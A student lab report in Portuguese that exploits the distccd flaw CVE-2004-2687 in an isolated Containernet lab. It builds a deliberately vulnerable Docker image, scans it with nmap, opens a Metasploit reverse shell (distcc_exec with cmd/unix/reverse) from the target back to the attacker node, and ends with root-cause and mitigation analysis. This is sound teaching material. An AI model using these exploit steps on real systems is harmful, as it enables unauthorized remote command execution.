<a name="exploracao-distcc-metasploit"></a>
# Exploração da Vulnerabilidade distcc (CVE-2004-2687) com Metasploit Framework

**Disciplina:** Segurança da Informação - UFRN/IMD

**Professor:** Ramon Fontes

**Aluno:** Nathan Martes Passos de Oliveira

**Atividade:** Exploitation and Post-Exploitation (Capítulo 6)

**Imagem publicada:** `nmpo/vulnerable-distcc:v1`

---

## Summary

Este documento descreve, de forma reproduzível, a exploração da vulnerabilidade
**CVE-2004-2687** no serviço `distccd` (daemon de compilação distribuída). O
cenário usa o Containernet/Mininet-WiFi com dois nós: **Alice** (alvo vulnerável)
e **Chuck** (estação de ataque).

A vulnerabilidade foi escolhida por representar uma classe distinta das exploradas
em sala: trata-se de **execução remota de comando (RCE) por ausência total de
autenticação** no daemon, e não de backdoor inserido em código (vsFTPd/UnrealIRCd)
nem de força bruta de credenciais (SSH/PostgreSQL). Como o serviço não vinha
iniciado automaticamente na imagem base, foi construída e publicada uma imagem
própria no Docker Hub, garantindo a reprodutibilidade.


## Table of Contents

---

- [1. Escolha da vulnerabilidade](#escolha)
- [2. Construção da imagem vulnerável](#construcao-imagem)
- [3. Publicação no Docker Hub](#publicacao)
- [4. Script de topologia](#topologia)
- [5. Execução do ambiente](#execucao)
- [6. Reconhecimento (nmap)](#reconhecimento)
- [7. Exploração (msfconsole)](#exploracao)
- [8. Evidência de pós-exploração](#evidencia)
- [9. Causa raiz e mitigação](#causa-raiz)

---

<a name="escolha"></a>
## 1. Escolha da vulnerabilidade

Foi escolhido o serviço **`distccd` (CVE-2004-2687)** por ser uma classe de
vulnerabilidade diferente das exploradas em sala e das já escolhidas por colegas.

Enquanto o Samba, feito por mim anteriormente e conduzido por outro colega, explora *injeção de comando por sanitização falha* e os backdoors
do vistos em sala exploram *código malicioso inserido no código-fonte*, o distcc explora
**execução remota de comando por ausência total de autenticação** no daemon de
compilação distribuída, um vetor conceitualmente distinto, baseado em falha de
projeto/configuração.

<a name="construcao-imagem"></a>
## 2. Construção da minha imagem vulnerável

O serviço `distccd` já está presente na imagem base `ramonfontes/vulnerable` e já
vem pré-configurado em modo vulnerável, porém **não é iniciado automaticamente**
pelo `services.sh`. A única modificação necessária foi garantir essa inicialização.

Suba um container interativo a partir da imagem base:

```bash
sudo docker run -it --name distcc-lab ramonfontes/vulnerable /bin/bash
```

Dentro do container, confirme o estado do distcc:

```bash
which distccd
# /usr/bin/distccd

cat /etc/default/distcc
# STARTDISTCC="true"
# ALLOWEDNETS="0.0.0.0/0"     <- aceita qualquer rede
# LISTENER="0.0.0.0"          <- escuta em todas as interfaces

grep -i distcc /services.sh
# (sem retorno, ou seja, o daemon NÃO sobe automaticamente)
```

Adicione a linha que inicia o daemon junto com a topologia:

```bash
echo 'distccd --daemon --allow 0.0.0.0/0 --listen 0.0.0.0 -p 3632' >> /services.sh
```

Teste manualmente antes de salvar a imagem:

```bash
distccd --daemon --allow 0.0.0.0/0 --listen 0.0.0.0 -p 3632
netstat -ltnp | grep 3632
```

**Resultado esperado:**

```
tcp   0   0 0.0.0.0:3632   0.0.0.0:*   LISTEN
```

Saia do container:

```bash
exit
```

<a name="publicacao"></a>
## 3. Publicação no Docker Hub

Para permitir a reprodução, a imagem modificada foi publicada sob
conta própria (`nmpo`).

```bash
sudo docker commit distcc-lab nmpo/vulnerable-distcc:v1
sudo docker login
sudo docker push nmpo/vulnerable-distcc:v1
```

**Resultado esperado:** apenas a camada modificada é enviada; as demais são
referenciadas da imagem base


### Dockerfile equivalente (reprodutibilidade)

Alternativamente à abordagem com `commit`, a modificação pode ser reconstruída de
forma documentada com o Dockerfile abaixo:

```dockerfile
# Imagem alvo vulnerável ao distcc (CVE-2004-2687)
# Resultado: nmpo/vulnerable-distcc:v1
FROM ramonfontes/vulnerable

# Faz o distccd iniciar junto com a topologia (via services.sh)
#   --daemon          : executa em segundo plano
#   --allow 0.0.0.0/0 : aceita conexões de qualquer origem (torna explorável)
#   --listen 0.0.0.0  : escuta em todas as interfaces
#   -p 3632           : porta padrão do distcc
RUN echo 'distccd --daemon --allow 0.0.0.0/0 --listen 0.0.0.0 -p 3632' >> /services.sh
```

```bash
sudo docker build -t nmpo/vulnerable-distcc:v1 .
sudo docker push nmpo/vulnerable-distcc:v1
```

<a name="topologia"></a>
## 4. Script de topologia

O script `lab-metasploit.py` segue o padrão do capítulo 6 do network-security. A única adaptação é a
imagem de **Alice**, que passa a usar a minha imagem própria (`nmpo/vulnerable-distcc:v1`);

```python
#!/usr/bin/python
import os

from containernet.net import Containernet
from containernet.cli import CLI
from containernet.term import makeTerm
from mininet.log import info, setLogLevel


def topology():
    """Create a network."""
    DISPLAY_ID = 0
    net = Containernet(ipBase='10.200.0.0/24')

    os.system('sudo xhost +local:docker')
    os.system('export DISPLAY=:{}'.format(DISPLAY_ID))

    info("*** Creating nodes\n")
    s1 = net.addSwitch('s1', failMode="standalone")

    alice1 = net.addDocker(
        'alice',
        dimage="nmpo/vulnerable-distcc:v1",
        cpu_shares=20,
        volumes=['/tmp/.X11-unix:/tmp/.X11-unix:rw'],
        environment={'DISPLAY': ":{}".format(DISPLAY_ID)},
        mac='00:00:00:00:00:01'
    )

    chuck1 = net.addDocker(
        'chuck',
        dimage="ramonfontes/seguranca",
        cpu_shares=20,
        volumes=['/tmp/.X11-unix:/tmp/.X11-unix:rw'],
        environment={'DISPLAY': ":{}".format(DISPLAY_ID)},
        mac='00:00:00:00:00:02'
    )

    info("*** Creating Links\n")
    net.addLink(s1, alice1)
    net.addLink(s1, chuck1)

    info("*** Starting network\n")
    net.build()
    s1.start([])

    alice1.cmd("echo '10.200.0.1 alice' > /etc/hosts && services.sh")
    makeTerm(chuck1, cmd="bash")

    info("*** Running CLI\n")
    CLI(net)

    info("*** Stopping network\n")
    net.stop()


if __name__ == '__main__':
    setLogLevel('info')
    topology()
```

<a name="execucao"></a>
## 5. Execução do ambiente

Baixe as duas imagens, limpe execuções anteriores e suba a topologia:

```bash
docker pull nmpo/vulnerable-distcc:v1
docker pull ramonfontes/seguranca
sudo mn -c
sudo python3 lab-metasploit.py
```

<a name="reconhecimento"></a>
## 6. Reconhecimento (nmap)

A partir do terminal de Chuck que abriu automaticamente, identifique o serviço e a versão na porta alvo:

```bash
chuck# nmap -sV 10.200.0.1 -p 3632
```

**Resultado esperado:**

```
Starting Nmap 7.80 ( https://nmap.org ) at 2026-11-17 16:55 GMT
Nmap scan report for 10.200.0.1
Host is up (0.00088s latency).

PORT     STATE SERVICE VERSION
3632/tcp open  distccd distccd v1 ((GNU) 4.2.4 (Ubuntu 4.2.4-1ubuntu4))
MAC Address: 00:00:00:00:00:01 (Xerox)
```

A presença do `distccd` ativo confirma que o `services.sh` da imagem própria
iniciou o daemon automaticamente.

<a name="exploracao"></a>
## 7. Exploração (msfconsole)

Ainda no terminal de Chuck, abra o console do Metasploit:

```bash
chuck# msfconsole
```

Busque e carregue o módulo:

```
msf > search distcc
```

**Resultado esperado:**

```
#  Name                             Disclosure Date  Rank       Check  Description
-  ----                             ---------------  ----       -----  -----------
0  exploit/unix/misc/distcc_exec    2002-02-01       excellent  Yes    DistCC Daemon Command Execution
```

```
msf > use exploit/unix/misc/distcc_exec
msf exploit(unix/misc/distcc_exec) > set RHOSTS 10.200.0.1
msf exploit(unix/misc/distcc_exec) > set payload cmd/unix/reverse
msf exploit(unix/misc/distcc_exec) > set LHOST 10.200.0.2
msf exploit(unix/misc/distcc_exec) > set LPORT 4444
msf exploit(unix/misc/distcc_exec) > exploit
```

Significado de cada parâmetro:
- `RHOSTS 10.200.0.1` define nosso alvo Alice
- `payload cmd/unix/reverse` aplica o reverse shell Unix (o alvo conecta de volta ao atacante)
- `LHOST 10.200.0.2` define o ip de Chuck, para onde o alvo "liga de volta"
- `LPORT 4444` define a porta em que Chuck fica à escuta

**Resultado esperado:**

```
[*] Started reverse TCP double handler on 10.200.0.2:4444
[*] Accepted the first client connection...
[*] Accepted the second client connection...
[*] Command: echo t0v8LWiTGZcvcbyM;
[*] Writing to socket A
[*] Writing to socket B
[*] Reading from sockets...
[*] B: "t0v8LWiTGZcvcbyM\r\n"
[*] Matching...
[*] A is input...
[*] Command shell session 1 opened (10.200.0.2:4444 -> 10.200.0.1:55668)
```

<a name="evidencia"></a>
## 8. Evidência de pós-exploração

Com a sessão de shell aberta, execute os comandos de verificação:

```bash
whoami
id
hostname
uname -a
ifconfig
```

**Resultado esperado:**

```
whoami
daemon

id
uid=1(daemon) gid=1(daemon) groups=1(daemon)

hostname
alice

uname -a
Linux alice 6.11.0-17-generic #17~24.04.2-Ubuntu SMP PREEMPT_DYNAMIC x86_64 GNU/Linux

ifconfig
alice-eth0  Link encap:Ethernet  HWaddr 00:00:00:00:00:01
            inet addr:10.200.0.1  Bcast:0.0.0.0  Mask:255.255.255.0
```

O retorno confirma shell remoto no host alvo (`alice`, 10.200.0.1), via reverse
shell conectado a Chuck (10.200.0.2:4444), executando como o usuário `daemon`.


<a name="causa-raiz"></a>
## 9. Causa raiz e mitigação

### Causa raiz (CVE-2004-2687)

O `distccd` aceita e executa tarefas de compilação de qualquer cliente da rede, sem qualquer autenticação. Como a tarefa de compilação pode conter comandos a executar, um atacante embute comandos arbitrários que o daemon roda no host. O problema é agravado pela configuração `ALLOWEDNETS="0.0.0.0/0"`, que libera toda origem. Comparando com o **Samba** - que eu tinha feito anteriormente -, embora ambos resultem em execução remota de código, o impacto imediato difere pelo princípio do menor privilégio. **O Samba rodava como root**, então o comprometimento foi total de imediato. Já **o distccd roda sob o usuário daemon, de baixo privilégio**. O atacante obtém apenas um ponto de apoio inicial e precisaria de uma escalada de privilégio local (aí já seria necessário explorar outras possíveis falhas) para chegar a root. Isso ilustra, na prática, por que rodar serviços com usuários dedicados e sem privilégio é uma defesa em profundidade eficaz, pois não impede a invasão, mas limita seu alcance.

### Mitigações

Referente às medidas de mitigação, a mais eficaz é a **restrição da origem das conexões (o  --allow/ALLOWEDNETS a IPs/sub-redes confiáveis, nunca 0.0.0.0/0)**, pois ele ataca a causa raiz e não os sintomas dele. Como o `distccd` só existe pois ele executa comandos de qualquer cliente sem autenticação, a barreira mais efetiva é limitar quem pode falar com ele. Mesmo que o serviço continue sem autenticar, um atacante fora da lista de origens permitidas não consegue nem iniciar o ataque.

Há outras formas de mitigação, porém eficazes contra apenas os sintomas. **Um Firewall bloqueando a porta 3632 de origens externas**, dependerá ainda de um FW correto e ativo, caso seja desabilitado, a vulnerabilidade acontece. **Executar o distcc somente dentro de uma rede de build isolada**, mas se houver uma máquina comprometida dentro da rede isolada, ainda sim vai ser explorado o distccd livremente. E, **desativar o serviço se não for necessário**, aparenta ser o mais seguro, pois se não existe, não há como acontecer ataques, porém só vai ser efetiva caso o distcc não seja necessário.

